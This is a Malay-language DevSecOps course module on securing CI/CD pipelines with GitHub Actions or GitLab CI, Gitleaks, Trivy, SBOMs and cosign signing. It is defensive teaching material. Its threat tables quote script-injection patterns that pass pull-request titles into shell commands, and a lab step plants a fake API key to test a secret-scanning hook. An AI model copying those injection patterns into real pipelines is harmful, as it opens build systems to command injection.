# Modul 6: CI/CD dan supply chain

**Hari 4, 9:00 pagi hingga 1:00 petang**

Dalam modul ini anda akan:

1. Faham kenapa **pipeline itu sendiri** ialah sasaran, dan kawalan asas untuk mengerasnya.
2. Membina pipeline dengan quality gate: secret, SAST, SCA, IaC, binaan imej, imbasan imej dan tolak ke Harbor. Pilih **GitHub Actions** atau **GitLab CI**; kedua-duanya diterangkan.
3. Menjana **SBOM**, menandatangani imej dengan **cosign**, dan mengesahkan tandatangan.
4. Menguji bahawa pintu **benar-benar menggagalkan** pipeline bila ada masalah.

> **Pilih platform anda** dalam menu kiri, di bawah **Platform CI (Modul 6)**. Bahagian bertanda "Platform: GitHub Actions" atau "Platform: GitLab CI" hanya dipaparkan untuk pilihan anda. Bahagian tanpa tanda terpakai untuk kedua-duanya.

> Prasyarat: Modul 1 hingga 5 siap, robot account Harbor `ci` daripada [Modul 4](../modul-4-container-iac/README.md#makmal-4-6-robot-account-untuk-ci), dan imej `:selamat` anda sudah ada di Harbor. Untuk GitHub: akaun GitHub. Untuk GitLab: GitLab anda sendiri (pada server anda) dengan akaun pengguna anda, dan runner jenis Docker yang didaftarkan pada GitLab itu.

## Jadual

| Masa | Aktiviti |
|---|---|
| 9:00 – 9:40 | Teori: pipeline sebagai sasaran, supply chain, penandatanganan |
| 9:40 – 10:30 | Makmal 6.1 dan 6.2: sediakan repo dan pembolehubah, cosign setempat |
| 10:30 – 10:45 | Rehat |
| 10:45 – 12:00 | Makmal 6.3: jalankan pipeline |
| 12:00 – 12:35 | Makmal 6.4: kerasnya pipeline |
| 12:35 – 1:00 | Makmal 6.5: uji pintu dan semakan |

## Di mana setiap makmal berjalan

| Makmal | Di mana | Apa yang berlaku |
|---|---|---|
| 6.1 | Laptop, ditambah GitLab/GitHub (UI) | Anda sediakan fail dalam repo, tolak ke GitLab/GitHub, dan isi pembolehubah. Pipeline penuh **belum** wujud. Push dalam 6.1 hanya mungkin menjalankan pipeline ringkas Makmal 2.8 (satu job `sast`) jika `.gitlab-ci.yml` itu sudah di-commit. |
| 6.2 | **Laptop sahaja (manual)** | Anda menjalankan `cosign` sendiri di terminal Ubuntu: tandatangan, sahkan dan lampirkan SBOM pada imej `:selamat` yang **sudah ada di Harbor** sejak Modul 4. Tiada pipeline terlibat. |
| 6.3 | **Dalam pipeline (GitLab Runner / GitHub Actions)** | Selepas fail pipeline penuh ditolak (6.3 Langkah 2), runner yang menjalankan setiap langkah secara automatik: imbasan kod, bina imej, Trivy, SBOM, tolak ke Harbor, tunggu imbasan Harbor, dan cosign. Anda hanya memerhati di **Build → Pipelines** (atau tab **Actions**). |
| 6.4 dan 6.5 | Pipeline, ditambah tetapan GitLab/GitHub | Anda baca fail pipeline, ubah tetapan perlindungan, dan tolak commit ujian untuk melihat pintu gagal. |

Jadi anda melihat cosign dan SBOM dalam dua tempat, pada **imej yang berbeza**: dengan tangan di laptop pada imej `:selamat` dari Modul 4 (6.2, supaya anda faham setiap arahan), kemudian secara automatik oleh pipeline pada imej baharu yang dibinanya sendiri, bertag hash commit (6.3). Tiada imej yang ditandatangani dua kali.

## Fail yang anda sediakan dalam modul ini

Semua fail berada dalam repo lab anda, `~/devsecops-lab`. Setiap makmal di bawah memberi langkah bernombor untuk setiap fail: **di mana**, **apa isinya**, **kenapa**, dan **cara mengesahkan** sebelum anda teruskan.

| # | Fail | Lokasi | Makmal | Masuk git? |
|---|---|---|---|---|
| 1 | Fail modul: `keselamatan.yml`, `gitlab-ci.yml`, `laravel-hash.patch` | akar repo (ditarik daripada repo instruktur) | 6.1 Langkah 1 | ya (sudah dijejaki) |
| 2 | `.gitignore` (tambah baris) | akar repo | 6.1 Langkah 2 | ya |
| 3 | `gitleaks-baseline.json` (dari Modul 1) | akar repo | 6.1 Langkah 3 | ya |
| 4 | `.trivyignore` (Trek A sahaja) | akar repo | 6.1 Langkah 4 | ya |
| 5 | `cosign.key` dan `cosign.pub` | akar repo | 6.2 Langkah 2 | `cosign.key` **tidak sekali-kali**; `cosign.pub` boleh |
| 6 | `.github/workflows/keselamatan.yml` (GitHub) atau `.gitlab-ci.yml` (GitLab) | dalam repo | 6.3 Langkah 1 | ya |
| 7 | Pembaikan Semgrep: `aspnet-app/Program.cs` (Trek A) atau `laravel-app/...` (Trek B) | dalam folder app | 6.3 Langkah 3 | ya |
| 8 | `.github/CODEOWNERS` (GitHub sahaja) | `.github/` | 6.4 | ya |
| 9 | Fail secret palsu untuk ujian | folder app, cawangan `uji-pintu` | 6.5 | dibuang semula |

---

## Teori ringkas

### Pipeline sebagai sasaran

Pipeline CI/CD memegang **kunci utama yang membuka semua sistem**: ia boleh membaca kod, memegang secret, menolak imej dan menyentuh produksi. Penyerang yang menguasai pipeline menguasai semua itu tanpa menyentuh app.

<div class="ci ci-gh" markdown="1">

| Ancaman | Contoh | Kawalan |
|---|---|---|
| Action pihak ketiga dikompromi | Action popular diubah untuk mencuri secret | **Sematkan action pada SHA commit**; kurangkan jumlah action pihak ketiga |
| `GITHUB_TOKEN` terlalu berkuasa | Token boleh menulis ke repo untuk semua job | `permissions:` minimum, **`contents: read`** |
| Secret bocor | Secret dicetak dalam log; dibaca oleh PR daripada fork | Secret hanya untuk job `push`, bukan `pull_request`; hantar melalui `env:` |
| Suntikan skrip | `run: echo ${{ github.event.pull_request.title }}` | Jangan interpolasi input tidak dipercayai dalam `run:`; guna `env:` |
| Tiada semakan pada cawangan utama | Sesiapa boleh menolak terus ke `main` | **Branch protection**: PR wajib, status check wajib, `CODEOWNERS` |
| Imej atau artifak diganti | Imej di registry diubah selepas dibina | **Tandatangan** imej; sahkan di admission (Modul 7) |
| Pakej palsu atau lapuk | Slopsquatting (Modul 3) | Fail kunci, SCA, SBOM |

</div>

<div class="ci ci-gl" markdown="1">

| Ancaman | Contoh | Kawalan |
|---|---|---|
| Imej job pihak ketiga dikompromi | Tag `image:` ditunjuk semula ke imej yang dirosakkan | Guna **versi tepat** (dan digest untuk komponen kritikal); guna imej yang anda uji sendiri |
| Token job terlalu berkuasa | `CI_JOB_TOKEN` boleh mencapai projek lain | Hadkan projek yang dibenarkan menggunakan token job (tetapan token job dalam Settings → CI/CD) |
| Secret bocor | Pembolehubah dicetak dalam log; dibaca oleh pipeline cawangan yang tidak dipercayai | Tandakan pembolehubah **Masked** dan **Protected** (hanya cawangan dilindungi menerimanya); job yang memegang secret hanya pada cawangan lalai |
| Suntikan skrip | `sh -c "echo $CI_MERGE_REQUEST_TITLE"` | Jangan hantar pembolehubah tidak dipercayai ke `sh -c` atau `eval`; rujuk sebagai `"$VAR"` yang dipetik |
| Tiada semakan pada cawangan utama | Sesiapa boleh menolak terus ke `main` | **Protected branch** (tiada sesiapa boleh push), **Pipelines must succeed** sebelum gabung |
| Imej atau artifak diganti | Imej di registry diubah selepas dibina | **Tandatangan** imej; sahkan di admission (Modul 7) |
| Pakej palsu atau lapuk | Slopsquatting (Modul 3) | Fail kunci, SCA, SBOM |

</div>

### Penjelajah pipeline

Klik setiap peringkat untuk melihat alat, arahan, syarat gagal dan masa yang kami ukur untuk app lab:

<div data-widget="pipeline"></div>

### Supply chain dan tandatangan

<div data-fig="rantaian-bekalan"></div>

**SBOM** (Modul 3) menyenaraikan apa yang ada dalam imej. **Tandatangan** membuktikan **siapa** yang membinanya dan bahawa ia tidak diubah. Gabungan kedua-duanya menjawab: *"adakah imej ini yang kita bina, dan apa yang ada di dalamnya?"*

**cosign** menandatangani imej OCI dan menyimpan tandatangan di registry yang sama. Ada dua cara:

- **Berasaskan kunci** (kita guna): anda ada pasangan kunci; kunci peribadi menandatangani, kunci awam mengesahkan. Mudah, tetapi anda mengurus kunci peribadi dengan selamat.
- **Tanpa kunci (keyless)**: tandatangan menggunakan identiti OIDC (cth GitHub Actions atau GitLab CI) dan log ketelusan awam Sigstore. Tiada kunci jangka panjang untuk dicuri, tetapi memerlukan akses ke perkhidmatan Sigstore dan rekod awam. Sesuai untuk produksi tetapi di luar skop makmal ini.

**SLSA** ialah rangka kerja yang menilai kematangan supply chain (siapa membina, bagaimana, dengan bukti apa). Apa yang kita bina hari ini ialah langkah awal ke arah itu.

---

## Makmal 6.1: Sediakan repo dan pembolehubah

**Tujuan.** Menyediakan fail yang pipeline perlukan dalam repo lab anda, kemudian menghantar repo itu ke platform CI.

Semua arahan dalam modul ini dijalankan dari akar repo lab:

```bash
cd ~/devsecops-lab
source alat.sh
```

### 6.1 Langkah 0 (GitLab CI sahaja): sediakan projek GitLab dan uji push

<div class="ci ci-gl" markdown="1">

Buat langkah ini **dahulu**, sebelum menyentuh fail pipeline: ia membuktikan laptop anda boleh menolak kod ke GitLab anda. Jika anda sudah melakukan Persediaan 4d (projek GitLab anda sudah berisi fail dan `git remote -v` menunjukkan `origin` ke GitLab anda dan `github` ke GitHub instruktur), langkau ke Langkah 1.

**GitLab siapa?** Anda menggunakan **GitLab anda sendiri**, yang dipasang pada server anda (atau GitLab organisasi anda). Instruktur tidak mencipta akaun atau projek untuk anda. Dalam langkah di bawah, gantikan dua pemegang tempat ini dengan nilai anda:

| Pemegang tempat | Maksud | Contoh |
|---|---|---|
| `<url-gitlab-anda>` | alamat GitLab anda, termasuk `https://` dan port jika bukan 443 | `https://gitlab.contoh.my` atau `https://10.0.0.5:8443` |
| `<pengguna>` | nama pengguna (atau kumpulan) GitLab yang akan memiliki projek | `ali` |

**Gambaran.** Anda **tidak** membuat folder baharu. Folder projek tempatan ialah repo lab yang sedia ada, `~/devsecops-lab` (jangan klon semula). Yang perlu dibuat hanyalah **projek kosong** di GitLab anda, kemudian `~/devsecops-lab` ditolak ke sana:

| Di mana | Nama | Nilai |
|---|---|---|
| Laptop (WSL Ubuntu) | folder repo | `~/devsecops-lab` |
| GitLab | pemilik projek (namespace) | `<pengguna>` |
| GitLab | nama projek | `devsecops-lab` |
| Git | remote `origin` (repo kerja anda, baca dan tulis) | `<url-gitlab-anda>/<pengguna>/devsecops-lab.git` |
| Git | remote `github` (repo instruktur, baca sahaja) | `https://github.com/ryzam/um-devsecops-lab.git` |

**Langkah 0a: semak sambungan ke GitLab.** Dalam terminal Ubuntu, tetapkan alamat GitLab anda sekali untuk sesi ini (tanpa `/` di hujung), kemudian uji:

```bash
GL='<url-gitlab-anda>'      # contoh: GL=https://gitlab.contoh.my
curl -s -o /dev/null -w "GitLab: %{http_code}\n" "$GL/users/sign_in"
```

**Sahkan.** Arahan mencetak `GitLab: 200`. Jika tidak, lihat jadual masalah di bawah sebelum meneruskan.

**Langkah 0b: cipta projek kosong di GitLab.** Dalam pelayar, buka `<url-gitlab-anda>` dan log masuk sebagai pengguna anda (elakkan `root` untuk kerja harian). Kemudian:

1. Klik **+** (atau **New project**) → **Create blank project**.
2. **Project name**: `devsecops-lab`. **Project URL**: pilih `<pengguna>` sebagai namespace. **Project slug** mesti `devsecops-lab`.
3. **Visibility Level**: **Private**.
4. **Nyahpilih** *Initialize repository with a README*. Ini penting: projek mesti **kosong sepenuhnya**, jika tidak push pertama ditolak (lihat jadual masalah).
5. Klik **Create project**.

**Sahkan.** Halaman projek memaparkan *"The repository for this project is empty"* bersama arahan push. Alamat dalam pelayar ialah `<url-gitlab-anda>/<pengguna>/devsecops-lab`.

> Jika anda sudah pernah mencipta projek `devsecops-lab` di GitLab anda, jangan cipta yang kedua: buka sahaja projek itu dan pastikan ia kosong (atau langkau ke Langkah 1 jika ia sudah berisi repo lab anda).

**Langkah 0c: sambungkan `~/devsecops-lab` kepada projek itu.** Selepas klon, `origin` menunjuk ke GitHub instruktur. Namakan semula ia `github` (untuk `git pull` fail modul nanti), kemudian jadikan GitLab anda `origin`. Gantikan `<pengguna>` dengan nama pengguna GitLab anda (`GL` sudah ditetapkan dalam Langkah 0a):

```bash
cd ~/devsecops-lab
U='<pengguna>'              # contoh: U=ali
git remote -v
git remote rename origin github
git remote add origin "$GL/$U/devsecops-lab.git"
git remote -v
```

**Kenapa.** `github` ialah repo instruktur di GitHub (baca sahaja; anda menarik fail modul daripadanya dengan `git pull github main`). `origin` ialah projek anda di GitLab (baca dan tulis), jadi `git push` biasa pergi ke sana.

**Sahkan.** `git remote -v` akhir menunjukkan **dua** remote, masing-masing dengan baris `(fetch)` dan `(push)`:

```text
github  https://github.com/ryzam/um-devsecops-lab.git (fetch)
github  https://github.com/ryzam/um-devsecops-lab.git (push)
origin  <url-gitlab-anda>/<pengguna>/devsecops-lab.git (fetch)
origin  <url-gitlab-anda>/<pengguna>/devsecops-lab.git (push)
```

URL `origin` mesti sama seperti alamat projek dalam pelayar, ditambah `.git`.

**`git remote -v` sebelum ini sudah menunjukkan nama lain?** Jika anda mengikut versi lama tutorial, repo anda mungkin ada `upstream` (GitHub instruktur) dan `gitlab` (GitLab lab lama). Selaraskan dengan nama baharu, kemudian semak semula dengan `git remote -v`:

```bash
git remote rename upstream github        # jika ada upstream
git remote remove gitlab                 # GitLab lab lama, tidak digunakan lagi
git remote get-url origin && git remote set-url origin "$GL/$U/devsecops-lab.git" \
  || git remote add origin "$GL/$U/devsecops-lab.git"
git remote -v
```

Jika `git remote rename origin github` memberi `error: remote github already exists`, langkah ini sudah dibuat: jalankan `git remote set-url origin "$GL/$U/devsecops-lab.git"` sahaja.

**Bermula dengan folder baharu, bukan `~/devsecops-lab`?** Jika anda mencipta folder baharu sendiri (contohnya `~/modul-cicd` dengan `git init`) dan mahu mengambil bahan lab dari GitHub instruktur ke dalamnya, `git pull github main` biasa gagal dengan `fatal: refusing to merge unrelated histories`. Sebabnya, folder baharu itu mempunyai sejarah git sendiri (atau commit pertamanya sendiri) yang tidak berkongsi commit dengan repo instruktur, jadi Git enggan menggabungkannya tanpa kebenaran jelas. Ingat: folder baharu tidak mengandungi pembaikan Modul 1 hingga 5 yang ada dalam `~/devsecops-lab`.

**Cara A (disyorkan): tarik seluruh repo lab dan benarkan sejarah berbeza.** Dari folder baharu anda (`GL` dan `U` seperti di atas):

```bash
cd ~/modul-cicd                       # folder baharu anda
git branch -M main                    # pastikan cawangan bernama main (git init lama memberi master)
git remote -v
git remote add github https://github.com/ryzam/um-devsecops-lab.git
git remote get-url origin >/dev/null 2>&1 || git remote add origin "$GL/$U/devsecops-lab.git"
git pull github main --no-rebase --no-edit --allow-unrelated-histories
git push -u origin main
```

`--allow-unrelated-histories` memberitahu Git bahawa anda sengaja menggabungkan dua sejarah yang tidak berkaitan; Git mencipta satu *merge commit* yang menyatukan fail anda dengan fail repo lab. Bendera ini hanya perlu sekali: selepas gabungan pertama, `git pull github main --no-rebase --no-edit` biasa berfungsi.

**Sahkan.** `ls` menunjukkan `aspnet-app`, `laravel-app`, `k8s`, `terraform` dan `gitlab-ci.yml`. `git remote -v` menunjukkan `github` ke repo instruktur dan `origin` ke GitLab anda, dan `git push` berakhir dengan `branch 'main' set up to track 'origin/main'`.

**Jika fail bertindih.** Jika folder baharu anda sudah ada fail dengan nama yang sama seperti dalam repo lab (contohnya `README.md` atau `.gitignore`), `git pull` berhenti dengan `CONFLICT (add/add): Merge conflict in <fail>` dan `Automatic merge failed`. Selesaikan konflik sebelum push:

```bash
git status                            # senarai fail bertanda "both added"
# buka setiap fail itu, pilih kandungan yang betul, dan buang penanda <<<<<<< ======= >>>>>>>
# atau ambil versi repo lab sepenuhnya:  git checkout --theirs <fail>
# atau kekalkan versi anda sepenuhnya:   git checkout --ours <fail>
git add <fail>
git commit --no-edit
git push -u origin main
```

Jika `git pull` memberi `untracked working tree files would be overwritten by merge`, fail itu belum di-commit dalam folder anda: commit dahulu (`git add -A && git commit -m "Fail saya"`) atau alihkannya keluar, kemudian ulang `git pull`.

**Pasang semula hook pre-commit (folder baharu sahaja).** Hook Gitleaks daripada [Makmal 1.5](../modul-1-secret/README.md#makmal-1-5-pre-commit-hook) berada dalam `.git/hooks/` di `~/devsecops-lab`. Folder itu tidak ikut `git pull`, `git push` atau klon, jadi folder baharu anda **tiada hook**. Ia juga tiada `alat.sh`, kerana fail itu tidak di-commit. Dari akar folder baharu:

```bash
cp ~/um-devsecops/devsecops-tutorial/00-persediaan/alat.sh .
cat > .git/hooks/pre-commit <<'EOF'
#!/usr/bin/env bash
source "$(git rev-parse --show-toplevel)/alat.sh" >/dev/null
gitleaks git --pre-commit --staged --redact --no-banner
EOF
chmod +x .git/hooks/pre-commit
```

**Sahkan.** Cuba commit secret palsu. Commit mesti **ditolak** oleh hook (`leaks found`, `exit=1`). Kemudian buang fail ujian itu:

```bash
echo 'api_key = "Zq8w3kLm2Pv9Xb7Nc4Rt6Yh1"' > uji-hook.txt
git add uji-hook.txt
git commit -m "uji hook"; echo "exit=$?"
git rm -q --cached uji-hook.txt && rm uji-hook.txt
```

Jika `exit=0` (commit berjaya), hook tidak berjalan: semak `ls -l .git/hooks/pre-commit` (mesti boleh dilaksana, `-rwx`), kemudian buang commit itu dengan `git reset --hard HEAD~1`.

> Hook hanya berjalan pada laptop anda, dan boleh dilangkau dengan `--no-verify`. Pipeline tidak menjalankan hook ini. Kawalan setara di server ialah job Gitleaks (`secret-detection`), yang mengimbas seluruh sejarah. Makmal 6.5 menguji kawalan itu.

**Cara B (alternatif): ambil beberapa fail sahaja.** Jika anda hanya perlukan fail tertentu (contohnya fail pipeline) tanpa menggabungkan sejarah:

```bash
git remote add github https://github.com/ryzam/um-devsecops-lab.git   # jika belum ada
git fetch github
git checkout github/main -- gitlab-ci.yml keselamatan.yml laravel-hash.patch
git add gitlab-ci.yml keselamatan.yml laravel-hash.patch
git commit -m "Ambil fail Modul 6 daripada repo lab"
```

Fail disalin dalam bentuk tepat seperti dalam repo lab, tetapi tiada sejarah yang digabung: untuk kemas kini kemudian, ulang `git fetch github` dan `git checkout github/main -- <fail>`. Pipeline penuh memerlukan folder app (`aspnet-app` atau `laravel-app`), `k8s` dan `terraform`, jadi untuk Modul 6 penuh, guna Cara A.

**Langkah 0d: pengesahan Git ke GitLab.** Git meminta *Username* dan *Password* semasa push. Gunakan nama pengguna GitLab anda dan **kata laluan GitLab** anda. Jika akaun anda menggunakan pengesahan dua faktor (2FA), atau kata laluan ditolak walaupun betul di pelayar, guna **personal access token** sebagai ganti kata laluan:

1. Di GitLab: avatar anda → **Edit profile** → **Access tokens** (dalam versi baharu: *Personal access tokens*) → **Add new token**.
2. Nama `laptop-wsl`, tarikh luput dalam beberapa minggu, skop **`write_repository`** sahaja.
3. Salin token itu terus ke dalam prompt *Password* Git. Jangan simpan token dalam fail repo, dan jangan tampal dalam chat atau tangkapan skrin.

Supaya Git tidak bertanya setiap kali push, simpan kelayakan dalam memori selama 4 jam (bukan dalam fail):

```bash
git config --global credential.helper 'cache --timeout=14400'
```

**Langkah 0e: tolak dan sahkan.**

```bash
git push -u origin main
git ls-remote origin main
git rev-parse main
```

**Sahkan.** `git push` berakhir dengan `branch 'main' set up to track 'origin/main'`. Dua hash daripada `git ls-remote` dan `git rev-parse` mesti **sama**: GitLab kini memegang commit yang sama dengan laptop anda. Selepas ini `git push` biasa (tanpa nama remote) menolak ke GitLab anda. Muat semula halaman projek dalam pelayar: anda akan melihat `aspnet-app`, `laravel-app`, `k8s` dan `terraform`. Jika `.gitlab-ci.yml` dari Makmal 2.8 sudah di-commit dan GitLab anda ada runner, pipeline juga mula berjalan (**Build → Pipelines**); itu dijangka.

**Masalah lazim**

| Mesej | Punca | Pembaikan |
|---|---|---|
| `Could not resolve host: ...` | WSL tidak tahu alamat nama GitLab anda | Semak ejaan `$GL`. Jika GitLab anda tiada DNS, tambah baris `<IP-server> <nama-gitlab>` dalam `/etc/hosts` Ubuntu (seperti Persediaan 4a). Jika baris itu hilang selepas restart, tetapkan `generateHosts = false` dalam `/etc/wsl.conf` dan `wsl --shutdown` |
| `Failed to connect to ... port ...` atau tamat masa | GitLab tidak berjalan, port disekat firewall server anda, atau port dalam URL salah | Semak GitLab hidup pada server anda dan port dibuka. Cuba `curl` Langkah 0a dari rangkaian lain (contohnya hotspot telefon) |
| `SSL certificate problem: unable to get local issuer certificate` atau `self-signed certificate` | Sijil GitLab anda ditandatangani oleh CA yang Ubuntu belum percayai | Salin sijil CA GitLab anda ke `/usr/local/share/ca-certificates/gitlab-ca.crt` dan jalankan `sudo update-ca-certificates` (cara sama seperti Persediaan 4b). Jangan matikan pengesahan sijil (`http.sslVerify false`) |
| `SSL routines::wrong version number` atau `Empty reply from server` | Skema atau port salah: contohnya `https://` pada port HTTP, atau port tertinggal | Guna alamat **tepat** seperti dalam pelayar: `git remote set-url origin <url-gitlab-anda>/<pengguna>/devsecops-lab.git` |
| `HTTP Basic: Access denied` atau `Authentication failed` | Kata laluan salah, akaun ada 2FA, atau Git menggunakan kelayakan lama yang disimpan | Guna personal access token (Langkah 0d). Kosongkan kelayakan lama: `git credential-cache exit` |
| `remote: The project you were looking for could not be found` | Namespace atau nama projek dalam URL salah, atau anda tiada akses | Bandingkan URL `git remote -v` dengan alamat projek dalam pelayar, huruf demi huruf |
| `fatal: refusing to merge unrelated histories` | Anda menarik dari `github` ke dalam folder baharu (`git init`) atau projek yang sejarahnya tidak berkongsi commit dengan repo lab | Cara A di atas: `git pull github main --no-rebase --no-edit --allow-unrelated-histories`, selesaikan konflik jika ada, kemudian `git push -u origin main`. Untuk beberapa fail sahaja: Cara B (`git fetch github` dan `git checkout github/main -- <fail>`) |
| `CONFLICT (add/add)` atau `Automatic merge failed` | Fail dengan nama sama wujud dalam folder anda dan dalam repo lab | `git status`, betulkan setiap fail *both added* (atau `git checkout --theirs <fail>` / `--ours <fail>`), `git add <fail>`, `git commit --no-edit` |
| `! [rejected] main -> main (fetch first)` | Projek dicipta dengan README, jadi GitLab sudah ada commit yang tiada pada laptop | Paling mudah: padam projek (**Settings → General → Advanced → Delete project**) dan cipta semula tanpa README. Atau gabungkan: `git pull --no-rebase --allow-unrelated-histories origin main`, kemudian push semula |
| `You are not allowed to push code to protected branches` | Peranan anda dalam projek bukan *Maintainer*/*Owner*, atau `main` dilindungi dengan *No one* untuk push | Pemilik projek boleh push. Untuk push pertama, semak **Settings → Repository → Protected branches** |
| `Invalid username or token. Password authentication is not supported` | Anda menolak ke GitHub instruktur (`origin` masih menunjuk ke `github.com/ryzam/...`), bukan GitLab | Jalankan `git remote -v`. Jika `origin` ialah GitHub instruktur, ulang Langkah 0c |
| `error: remote origin already exists` | `origin` belum dinamakan semula, atau sudah ditetapkan sebelum ini | Jalankan `git remote -v`. Jika `origin` ialah GitHub instruktur: `git remote rename origin github` dahulu. Jika `origin` sudah GitLab anda tetapi URL salah: `git remote set-url origin "$GL/$U/devsecops-lab.git"` |
| `fatal: 'gitlab' does not appear to be a git repository` | Arahan lama menggunakan remote `gitlab`, yang kini dinamakan `origin` | Guna `git push origin main` (atau `git push` sahaja) |
| Tidak pasti remote mana menunjuk ke mana | | `git remote -v`: `origin` mesti GitLab anda, `github` mesti `github.com/ryzam/um-devsecops-lab` |

</div>

### 6.1 Langkah 1: tarik fail modul daripada repo instruktur

**Apa.** Tiga fail Modul 6 ada dalam repo lab instruktur: `keselamatan.yml` (pipeline GitHub Actions), `gitlab-ci.yml` (pipeline GitLab CI) dan `laravel-hash.patch` (tampalan bcrypt Trek B, Makmal 6.3). Tarik ke dalam repo anda; tiada salinan dari `~/um-devsecops`.

```bash
git remote -v
git pull --no-rebase --no-edit github main
```

`github` ialah remote repo instruktur (Langkah 0c atau Persediaan 4d). Jika `git remote -v` menunjukkan `github.com/ryzam/um-devsecops-lab` dengan nama lain (contohnya `upstream`, atau `origin` jika anda belum menukar remote), guna nama itu sebagai ganti `github`.

**Kenapa.** Fail yang anda salin dengan tangan dari pelayar mudah rosak (inden YAML hilang, baris terpotong). `git pull` memberi fail yang sama bait demi bait seperti yang kami uji.

**Sahkan.**

```bash
ls keselamatan.yml gitlab-ci.yml laravel-hash.patch
```

Ketiga-tiga nama mesti dipaparkan tanpa `No such file`.

- **`untracked working tree files would be overwritten by merge`**: anda pernah menyalin salah satu fail ini sendiri. Alihkan salinan lama, kemudian ulang `git pull`: `mkdir -p ~/modul6-lama && mv keselamatan.yml gitlab-ci.yml laravel-hash.patch ~/modul6-lama/ 2>/dev/null`
- **`Your local changes ... would be overwritten`**: simpan perubahan anda dahulu (`git stash`), ulang `git pull`, kemudian `git stash pop`.
- **Folder `~/devsecops-lab` tiada**: berhenti dan beritahu instruktur. Jangan klon semula repo lab.

### 6.1 Langkah 2: `.gitignore`: fail yang tidak boleh masuk git

**Apa.** Tambah lima corak di hujung `.gitignore` (fail ini sudah ada; `>>` menambah, bukan menulis ganti). Jalankan **sekali** sahaja:

```bash
cat >> .gitignore <<'EOF'
zap-hasil/
*.sarif
sbom*.json
cosign.key
/cosign
EOF
```

**Kenapa.** Dalam Langkah 5 anda menjalankan `git add -A`, yang menambah **semua** fail. `cosign.key` (Makmal 6.2) ialah kunci peribadi anda: jika ia masuk git, sesiapa yang membaca repo boleh menandatangani imej sebagai anda. `zap-hasil/`, `*.sarif` dan `sbom*.json` ialah output imbasan yang dijana semula setiap kali, dan `/cosign` ialah binari yang dimuat turun dalam Makmal 6.2.

**Sahkan.**

```bash
tail -5 .gitignore
git check-ignore -v cosign.key cosign sbom.cdx.json zap-hasil/pelan.json
```

`git check-ignore` mesti mencetak **empat** baris, satu untuk setiap nama, bersama baris `.gitignore` yang mengabaikannya. Fail itu belum perlu wujud. Jika `tail` menunjukkan corak yang sama dua kali (anda menjalankan blok itu dua kali), tidak mengapa, tetapi anda boleh membuang pendua dengan `nano .gitignore`.

### 6.1 Langkah 3: `gitleaks-baseline.json`: secret lama yang sudah diterima

**Apa.** Fail baseline yang anda jana dalam [Makmal 1.6](../modul-1-secret/README.md#makmal-1-6-baiki-baseline-dan-tindak-balas) (Langkah 3: baseline). Ia menyenaraikan secret lama dalam sejarah git yang sudah diputar, supaya pintu Gitleaks hanya gagal untuk secret **baharu**.

**Kenapa.** Pipeline mengimbas seluruh sejarah git. Tanpa baseline, job Gitleaks gagal pada secret lama makmal yang memang sengaja ada dalam sejarah, dan pintu itu tidak berguna.

**Sahkan.**

```bash
ls -l gitleaks-baseline.json
gitleaks git . --no-banner --baseline-path gitleaks-baseline.json -l error; echo "exit=$?"
```

`exit=0` bermakna baseline masih sepadan dengan sejarah anda. Jika fail tiada, atau `exit=1` hanya kerana secret lama makmal (bukan secret yang anda tambah sendiri), jana semula baseline seperti dalam Modul 1, kemudian ulang arahan semakan:

```bash
gitleaks git . --no-banner -f json -r gitleaks-baseline.json -l error
```

**Ralat `could not open gitleaks-baseline.json`?** Fail baseline belum wujud dalam folder ini (contohnya anda bermula dengan folder baharu, atau Makmal 1.6 Langkah 3 belum dibuat). Jana baseline dahulu dari akar repo:

```bash
gitleaks git . --no-banner -r gitleaks-baseline.json
ls -l gitleaks-baseline.json
```

Arahan ini mengimbas sejarah git dan menulis semua temuan semasa ke `gitleaks-baseline.json` (format JSON). Ia mungkin mencetak `leaks found` dan `exit=1`: itu dijangka, kerana temuan itulah yang sedang direkodkan sebagai baseline. Kemudian ulang arahan asal di atas (`gitleaks git . --no-banner --baseline-path gitleaks-baseline.json -l error`); kali ini ia mesti memberi `exit=0`.

> Baseline menerima **semua** temuan yang wujud sekarang. Selepas menjananya, baca senarai temuan dalam fail itu dan pastikan semuanya secret lama makmal atau secret yang sudah diputar (`grep '"RuleID"\|"File"' gitleaks-baseline.json`).

**Masalah lazim**

| Mesej | Punca | Pembaikan |
|---|---|---|
| `could not open gitleaks-baseline.json` atau `no such file or directory` | Fail baseline belum dijana dalam folder repo ini | `gitleaks git . --no-banner -r gitleaks-baseline.json`, kemudian ulang `gitleaks git . --no-banner --baseline-path gitleaks-baseline.json -l error` |
| `exit=1` dengan `leaks found` semasa menjana baseline | Dijangka: temuan sedang direkodkan | Abaikan; jalankan semakan dengan `--baseline-path` |
| `exit=1` semasa semakan dengan `--baseline-path` | Ada secret baharu selepas baseline dijana, atau baseline lapuk | Baca temuan. Jika ia secret lama makmal, jana semula baseline; jika secret baharu anda, keluarkan ia (Modul 1) |
| Job Gitleaks dalam pipeline gagal pada secret lama makmal, walaupun semakan setempat `exit=0` | `gitleaks-baseline.json` belum di-commit, jadi pipeline berjalan tanpa baseline (ia hanya guna `--baseline-path` jika fail wujud) | `git add gitleaks-baseline.json`, commit dan push (Langkah 5) |

### 6.1 Langkah 4: `.trivyignore` (Trek A sahaja): risiko yang diterima

<div class="trk trk-a" markdown="1">

**Apa.** Satu baris yang menerima CVE-2025-6965 (`SQLitePCLRaw.lib.e_sqlite3`, tiada versi dibaiki) sehingga tarikh luput, sama seperti [Makmal 3.4](../modul-3-sca/README.md#makmal-3-4-bila-tiada-versi-yang-dibaiki). Makmal 3.4 membuang fail ini pada akhirnya (`rm -f .trivyignore`), jadi cipta semula:

```bash
echo "CVE-2025-6965 exp:2027-01-31" > .trivyignore
```

**Kenapa.** Job SCA dalam pipeline (`trivy fs ... --exit-code 1`) membaca `.trivyignore` di akar repo. Tanpanya, job SCA gagal pada CVE yang tiada pembaikan. Selepas tarikh luput, CVE itu muncul semula dan pipeline gagal: itulah yang memaksa semakan semula.

**Sahkan.**

```bash
trivy fs --scanners vuln --severity HIGH,CRITICAL --exit-code 1 aspnet-app > /dev/null; echo "exit=$?"
```

`exit=0` bermakna pintu SCA akan lulus. Jika `exit=1`, jalankan tanpa `> /dev/null` dan lihat CVE yang masih tinggal: baiki pakej itu seperti dalam Modul 3.

</div>

<div class="trk trk-b" markdown="1">

Trek B tidak memerlukan `.trivyignore`: semua vulnerability pakej dibaiki dalam Modul 3. Sahkan:

```bash
trivy fs --scanners vuln --severity HIGH,CRITICAL --exit-code 1 laravel-app > /dev/null; echo "exit=$?"
```

